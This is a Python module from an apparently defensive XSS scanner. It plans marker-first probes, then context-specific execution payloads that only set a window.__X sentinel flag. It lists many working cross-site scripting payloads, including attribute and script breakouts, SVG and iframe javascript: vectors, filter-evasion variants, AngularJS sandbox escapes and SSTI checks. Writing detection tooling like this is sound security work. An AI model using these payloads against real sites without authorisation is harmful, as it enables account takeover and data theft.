"""Marker-first, bounded, non-destructive probe planner.

Every probe carries a unique random marker. Stage 1 is always a harmless MARKER probe (no HTML/JS
metacharacters) to learn whether and where input is reflected. Only if a marker reflects do we plan
context-tailored EXECUTION probes, and those do nothing but set a per-marker flag on `window.__X`
(no persistence, no exfiltration, no navigation off-target, no destructive action).

The execution sentinel is the same idea the existing oracle uses (`window.__xss`), generalized to a
per-probe token so many candidates can be told apart. The browser oracle — not the model — decides
whether execution actually happened.
"""
from __future__ import annotations

import json
import secrets
from dataclasses import dataclass


def new_marker() -> str:
    return "xz" + secrets.token_hex(4)


@dataclass
class Probe:
    marker: str
    kind: str            # "marker" | "exec"
    context: str         # target context this probe is shaped for
    payload: str
    delivery: str        # "query" | "hash" | "form"
    note: str = ""
    raw_signature: str = ""   # dangerous literal that must reflect UNENCODED for the payload to be live


def _signature(payload: str) -> str:
    """The dangerous fragment that must survive unencoded for the browser to parse the injection.
    If the response HTML-encodes it (&lt;img…), the signature won't be found -> not live.
    Prefers tag-level anchors (<) over attribute-level ones (javascript:, on*=) because
    tags require < which is always encoded by proper sanitizers."""
    pl = payload.lower()
    # Tag anchors first — these contain < which is reliably encoded
    for anchor in ("--><", "</script>", '"><', "<img", "<svg", "<details", "<body",
                   "<input", "<video", "<iframe", "<math", "<marquee",
                   "<embed", "<object", "<meta"):
        i = pl.find(anchor) if anchor[0] != '"' else payload.find(anchor)
        if i >= 0:
            return payload[i:i + 24]
    # Attribute/protocol anchors — only if no tag anchor found
    for anchor in ("javascript:", "onmouseover=", "onfocus=", "ontoggle=",
                   "onload=", "onerror=", "onbegin="):
        i = pl.find(anchor)
        if i >= 0:
            return payload[i:i + 24]
    # JS breakout: use ";window. as signature — ";  alone matches safe script closings
    for anchor in ('";window.', "`;", '";'):
        i = payload.find(anchor)
        if i >= 0:
            return payload[i:i + 24]
    return payload[:20]


# Execution payloads by context. Each only sets window.__X['<MARKER>']=1 on execution.
def _exec_payloads(marker: str, context: str, delivery: str = "query") -> list[tuple[str, str]]:
    hit = f"window.__X['{marker}']=1"
    img = f"<img src=x onerror=\"{hit}\">"
    hit_nq = f"window.__X.{marker}=1"
    out = []
    if context in ("html_text", "unknown", "dom_html"):
        out.append((f"<span>{marker}</span>{img}", "html_text img-onerror"))
    if context in ("html_attr", "html_attr_quoted", "unknown"):
        out.append((f"\"><img src=x onerror=\"{hit}\">", "quoted(dq) attr breakout"))
        out.append((f"'><img src=x onerror='{hit}'>", "quoted(sq) attr breakout"))
        # srcdoc/iframe: entity-encoded payload executes inside srcdoc, reaches parent via parent.window
        parent_hit = f"(parent.window.__X||window.__X)['{marker}']=1"
        out.append((f"&lt;img src=x onerror=&quot;{parent_hit}&quot;&gt;", "srcdoc entity img-onerror"))
        out.append((f"&lt;svg onload=&quot;{parent_hit}&quot;&gt;", "srcdoc entity svg-onload"))
    if context in ("html_attr_unquoted",):
        out.append((f"{marker} onmouseover={hit} x", "unquoted attr handler"))
    if context in ("js_string", "unknown"):
        out.append((f"{marker}\";{hit};//", "js string breakout"))
        out.append((f"{marker}</script><img src=x onerror=\"{hit}\">", "script close + img"))
        # Quote-free variant for endpoints that escape " but not < /
        out.append((f"{marker}</script><img src=x onerror={hit_nq}>", "script close + img(noquote)"))
        out.append((f"{marker}</script><svg onload={hit_nq}>", "script close + svg(noquote)"))
    if context in ("url", "html_attr_url"):
        out.append((f"javascript:{hit}", "javascript: url"))
    if context in ("dom_html",):
        out.append((img, "dom innerHTML img-onerror"))
    if context in ("svg", "unknown"):
        out.append((f"<svg onload=\"{hit}\">", "svg onload"))
        out.append((f"<svg><foreignObject>{img}</foreignObject></svg>", "svg foreignObject"))
        out.append((f"<svg><animate onbegin=\"{hit}\"/>", "svg animate onbegin"))
        out.append((f"<svg><set onbegin=\"{hit}\"/>", "svg set onbegin"))
    if context in ("mathml",):
        out.append((f"<math><mtext>{img}</mtext></math>", "mathml context switch"))
    if context in ("css", "style"):
        out.append((f"</style>{img}", "style tag breakout"))
    if context in ("html_comment",):
        out.append((f"-->{img}<!--", "html comment breakout"))
    if context in ("js_block_comment",):
        out.append((f"*/{hit};/*", "js block comment breakout"))
        out.append((f"*/\n{hit};//", "js block comment breakout newline"))
        out.append((f"*/</script>{img}<!--", "js block comment script close breakout"))
    if context in ("js_line_comment",):
        out.append((f"\n{hit};//", "js line comment breakout"))
        out.append((f"\n</script>{img}<!--", "js line comment script close breakout"))
    if context in ("template",):
        out.append((f"{{{{{hit}}}}}", "template expression eval"))
        out.append((f"<%={hit}%>", "erb-style template eval"))
    if context in ("postmessage",) or delivery == "postmessage":
        out.append((img, "postmessage raw HTML"))
        for key in ("html", "data", "content", "message"):
            out.append((json.dumps({key: img}), f"postmessage JSON .{key}"))
    if not out:
        out.append((img, "default img-onerror"))
    return out


def _evasion_payloads(marker: str, context: str) -> list[tuple[str, str]]:
    """OWASP evasion variants — only used when standard probes fail against a filter."""
    hit = f"window.__X['{marker}']=1"
    img = f"<img src=x onerror=\"{hit}\">"
    out = []
    if context in ("html_text", "unknown", "dom_html"):
        out.append((f"<details open ontoggle=\"{hit}\">", "OWASP details ontoggle"))
        out.append((f"<svg onload=\"{hit}\">", "OWASP svg onload"))
        out.append((f"<body onload=\"{hit}\">", "OWASP body onload"))
        out.append((f"<input onfocus=\"{hit}\" autofocus>", "OWASP input autofocus"))
        out.append((f"<video><source onerror=\"{hit}\"></video>", "OWASP video source onerror"))
        out.append((f"<iframe src=\"javascript:{hit}\">", "OWASP iframe javascript: src"))
        # iframe javascript: runs in child frame; also set on parent for oracle detection
        parent_hit = f"parent.window.__X['{marker}']=1"
        out.append((f"<iframe src=\"javascript:{parent_hit}\">", "OWASP iframe javascript: parent"))
        out.append((f"<math><mtext>{img}</mtext></math>", "OWASP math mtext"))
        out.append((f"<marquee onstart=\"{hit}\">", "OWASP marquee onstart"))
        # Enhanced event handler evasion (Gap 4: filter bypass)
        out.append((f"<img/src=x onerror={hit}>", "evasion no-quote no-space"))
        out.append((f"<svg/onload={hit}>", "evasion svg slash-tag"))
        out.append((f"<img src=x oNeRrOr=\"{hit}\">", "evasion mixed-case handler"))
        out.append((f"<img src=x onerror\t=\t\"{hit}\">", "evasion tab-separated"))
        out.append((f"<img src=x onerror\n=\"{hit}\">", "evasion newline before eq"))
        out.append((f"<object data=\"javascript:{hit}\">", "evasion object data"))
        out.append((f"<embed src=\"javascript:{hit}\">", "evasion embed src"))
        out.append((f"<a href=\"javascript:{hit}\">click</a>", "evasion anchor href"))
        out.append((f"<img src=x onerror='{hit}'>", "evasion single-quoted handler"))
        out.append((f"<img src onerror=\"{hit}\">", "evasion bare src attr"))
        out.append((f"<input type=image src=x onerror=\"{hit}\">", "evasion input image onerror"))
        out.append((f"<xss onpointerover=\"{hit}\">hover</xss>", "evasion custom tag pointerover"))
        out.append((f"<audio src=x onerror=\"{hit}\">", "evasion audio onerror"))
        parent_hit = f"parent.window.__X['{marker}']=1"
        out.append((f"<iframe src='javascript:{parent_hit}'>", "evasion iframe javascript sq"))
        out.append((f"<embed src='javascript:{parent_hit}'>", "evasion embed javascript sq"))
        out.append((f"</SCRIPT>{img}", "evasion case-bypass script close"))
        out.append((f"</ScRiPt>{img}", "evasion mixed-case script close"))
    if context in ("html_attr", "html_attr_quoted"):
        out.append((f"\" onfocus=\"{hit}\" autofocus x=\"", "OWASP dq onfocus autofocus"))
        out.append((f"\" onmouseover=\"{hit}\" x=\"", "OWASP dq onmouseover"))
        out.append((f"\" onpointerover=\"{hit}\" x=\"", "evasion dq pointerover"))
        out.append((f"\" onanimationstart=\"{hit}\" style=\"animation:x\" x=\"", "evasion dq animationstart"))
        out.append((f"</SCRIPT>{img}", "evasion attr case-bypass script close"))
        out.append((f"\"></SCRIPT>{img}", "evasion attr breakout + script close"))
    if context in ("html_attr_unquoted",):
        out.append((f"{marker} onfocus={hit} autofocus", "OWASP onfocus autofocus"))
    if context in ("url",):
        out.append((f"java\tscript:{hit}", "OWASP tab in javascript: url"))
        out.append((f"java&#09;script:{hit}", "evasion entity tab javascript"))
    if context in ("html_attr_url",):
        # javascript: only executes in navigable attributes (a href, iframe src),
        # not in <img src>, so only flag if oracle confirms execution
        out.append((f"\"><a href=\"javascript:{hit}\">click", "evasion attr breakout to anchor href"))
        out.append((f"\" onfocus=\"{hit}\" autofocus x=\"", "evasion url attr onfocus"))
    if context in ("html_comment",):
        out.append((f"-->{img}<!--", "OWASP comment breakout"))
    return out


def _ssti_payloads(marker: str) -> list[tuple[str, str]]:
    """Server-Side Template Injection payloads for Jinja2, AngularJS, etc."""
    hit = f"window.__X['{marker}']=1"
    img = f"<img src=x onerror=\"{hit}\">"
    out = []
    # AngularJS sandbox escape (works on angular 1.x with ng-app)
    angular_on = "{{$on.constructor('window.__X[\\'" + marker + "\\']=1')()}}"
    out.append((angular_on, "SSTI angular $on.constructor"))
    angular_cc = "{{constructor.constructor('return window.__X[\\'" + marker + "\\']=1')()}}"
    out.append((angular_cc, "SSTI angular constructor.constructor"))
    # AngularJS class-based sandbox escape
    angular_char = "{{'a'.constructor.prototype.charAt=[].join;$eval('x=1')}}" + img
    out.append((angular_char, "SSTI angular charAt override"))
    # Jinja2-safe: arithmetic check (marker to confirm SSTI exists)
    out.append(("${7*7}", "SSTI expression check"))
    out.append(("{{7*7}}", "SSTI Jinja2 expression check"))
    # Direct HTML injection through template (if template renders HTML unescaped)
    out.append((img, "SSTI direct HTML injection"))
    out.append((f"<svg onload=\"{hit}\">", "SSTI svg onload injection"))
    return out


def _gadget_payloads(marker: str) -> list[tuple[str, str]]:
    """Probes for script gadgets that read data attributes / hash and eval them."""
    hit = f"window.__X['{marker}']=1"
    img = f"<img src=x onerror=\"{hit}\">"
    return [
        (f"<%= {hit} %>", "gadget lodash/erb template eval"),
        (f"${{{hit}}}", "gadget ES template literal eval"),
        (f"{{{{{hit}}}}}", "gadget mustache/angular eval"),
        (hit, "gadget direct eval"),
        (f"1;{hit};", "gadget semicolon-separated eval"),
        (img, "gadget innerHTML img-onerror"),
    ]


def dom_sink_probes(marker: str, sink_type: str = "eval") -> list[tuple[str, str]]:
    """Probes for DOM-based sinks: eval(), jQuery $(), etc."""
    hit = f"window.__X['{marker}']=1"
    out = []
    if sink_type == "eval":
        out.append((hit, "eval direct execution"))
        out.append((f"1;{hit};", "eval semicolon-separated"))
        out.append((f"1){hit}//", "eval paren-close breakout"))
    elif sink_type == "jquery":
        img = f"<img src=x onerror=\"{hit}\">"
        out.append((img, "jQuery selector img-onerror"))
        out.append((f"<div onmouseover=\"{hit}\">x</div>", "jQuery selector mouseover"))
        out.append((f"#<img src=x onerror='{hit}'>", "jQuery hash + img"))
    return out


def js_code_probe(delivery: str) -> "Probe":
    """A harmless JS-EXECUTION probe for code sinks (eval/Function/string-timer/script-element/
    event-handler) that consume input as code and do NOT reflect it. Confirmation is by the
    sentinel, not reflection. Non-destructive: only sets window.__X[marker]."""
    m = new_marker()
    payload = f"window.__X['{m}']=1"
    return Probe(marker=m, kind="exec", context="js_code", payload=payload, delivery=delivery,
                 note="js-code execution probe", raw_signature="")


def plan(candidate: dict, stage: str = "marker") -> list[Probe]:
    """candidate: {url, param, method, content_type, context, input_type, delivery}.
    stage 'marker' -> one marker probe; stage 'exec' -> context execution probes."""
    ctx = candidate.get("context", "unknown")
    delivery = candidate.get("delivery", "query")
    if stage == "marker":
        m = new_marker()
        return [Probe(marker=m, kind="marker", context=ctx, payload=m, delivery=delivery,
                      note="harmless reflection marker")]
    probes = []
    for payload, note in _exec_payloads(new_marker(), ctx, delivery):
        if "window.__X['" in payload:
            m = payload.split("'")[1]
        elif "window.__X." in payload:
            # dot-notation: window.__X.MARKER=1
            import re as _re
            _dm = _re.search(r"window\.__X\.([a-zA-Z0-9_]+)", payload)
            m = _dm.group(1) if _dm else new_marker()
        elif "(parent.window.__X||window.__X)['" in payload:
            m = payload.split("'")[1]
        else:
            m = new_marker()
        probes.append(Probe(marker=m, kind="exec", context=ctx, payload=payload,
                            delivery=delivery, note=note, raw_signature=_signature(payload)))
    return probes
